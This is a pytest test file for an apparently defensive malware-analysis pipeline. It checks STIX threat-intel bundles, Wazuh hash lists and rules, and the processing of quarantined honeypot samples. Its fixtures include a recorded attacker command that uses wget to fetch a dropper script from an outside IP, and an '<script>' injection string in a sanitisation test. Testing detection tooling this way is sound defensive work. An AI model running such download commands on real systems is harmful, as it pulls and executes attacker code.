import hashlib
import http.server
import json
import shutil
import threading
import xml.etree.ElementTree as ET
from typing import ClassVar

import pytest
import stix2

from specimen import analyzer, pipeline, stix, wazuh
from tests.conftest import FIXTURES


@pytest.fixture
def static_report():
    return analyzer.analyse_file(
        FIXTURES / "dropper.sh", detonate=False, source={"url": "http://203.0.113.50/x.sh", "src_ip": "198.51.100.99"}
    )


def test_bundle_is_valid_stix_with_expected_objects(static_report):
    bundle = json.loads(stix.build_bundle(static_report).serialize())
    parsed = stix2.parse(bundle, allow_custom=True)
    types = [o.type for o in parsed.objects]
    for kind in (
        "identity",
        "file",
        "malware",
        "indicator",
        "attack-pattern",
        "relationship",
        "report",
        "url",
        "ipv4-addr",
    ):
        assert kind in types
    indicator = next(o for o in parsed.objects if o.type == "indicator")
    assert indicator.pattern == f"[file:hashes.'SHA-256' = '{static_report['static']['sha256']}']"


def test_bundle_ids_are_deterministic(static_report):
    first = {o["id"] for o in json.loads(stix.build_bundle(static_report).serialize())["objects"]}
    second = {o["id"] for o in json.loads(stix.build_bundle(static_report).serialize())["objects"]}
    assert first == second


def test_wazuh_list_is_idempotent_and_sanitised(tmp_path):
    target = tmp_path / "lists" / wazuh.LIST_NAME
    sha = "a" * 64
    assert wazuh.update_list(target, sha, "Mirai / evil:<script>") is True
    assert wazuh.update_list(target, sha, "Mirai / evil:<script>") is False
    assert target.read_text() == f"{sha}:Mirai / evilscript\n"


def test_wazuh_rule_is_well_formed():
    root = ET.fromstring(wazuh.RULE_XML.split("-->", 1)[1])
    rule = root.find("rule")
    assert rule.get("id") == "100700"
    assert rule.find("list").get("field") == "sha256"


class _Herald(http.server.BaseHTTPRequestHandler):
    received: ClassVar[list] = []

    def do_POST(self):
        _Herald.received.append(json.loads(self.rfile.read(int(self.headers["Content-Length"]))))
        self.send_response(200)
        self.end_headers()

    def log_message(self, *args):
        pass


def test_pipeline_processes_queue_once(tmp_path):
    quarantine, reports, outbox = tmp_path / "q", tmp_path / "r", tmp_path / "out"
    quarantine.mkdir()
    data = (FIXTURES / "dropper.sh").read_bytes()
    sha = hashlib.sha256(data).hexdigest()
    shutil.copy(FIXTURES / "dropper.sh", quarantine / f"payload_{sha[:16]}.quarantine")
    events = tmp_path / "shadowpot.json"
    events.write_text(
        json.dumps(
            {
                "timestamp": "2026-12-02T01:00:00+00:00",
                "session_id": "s1",
                "source": {"ip": "198.51.100.99"},
                "command": "wget http://203.0.113.50/x.sh",
                "extra": {"captured_files": [{"url": "http://203.0.113.50/x.sh", "sha256": sha, "downloaded": True}]},
            }
        )
        + "\n"
    )
    httpd = http.server.HTTPServer(("127.0.0.1", 0), _Herald)
    threading.Thread(target=httpd.serve_forever, daemon=True).start()
    wazuh_list = tmp_path / "specimen-malware"

    p = pipeline.Pipeline(
        quarantine,
        reports,
        events,
        outbox,
        wazuh_list,
        f"http://127.0.0.1:{httpd.server_address[1]}/event",
        detonate=False,
        wazuh_reload=f"touch {tmp_path / 'reloaded'}",
    )
    done = p.run_once()
    httpd.shutdown()

    assert len(done) == 1
    report = json.loads((reports / sha[:16] / "report.json").read_text())
    assert report["source"]["src_ip"] == "198.51.100.99"
    assert (reports / sha[:16] / "report.md").exists()
    assert (outbox / f"{sha}.json").exists()
    assert sha in wazuh_list.read_text()
    assert _Herald.received[-1]["channel"] == "orange-soapstone"
    assert (tmp_path / "reloaded").exists()  # list changed, so Wazuh was told to reload
    assert p.run_once() == []  # already analysed
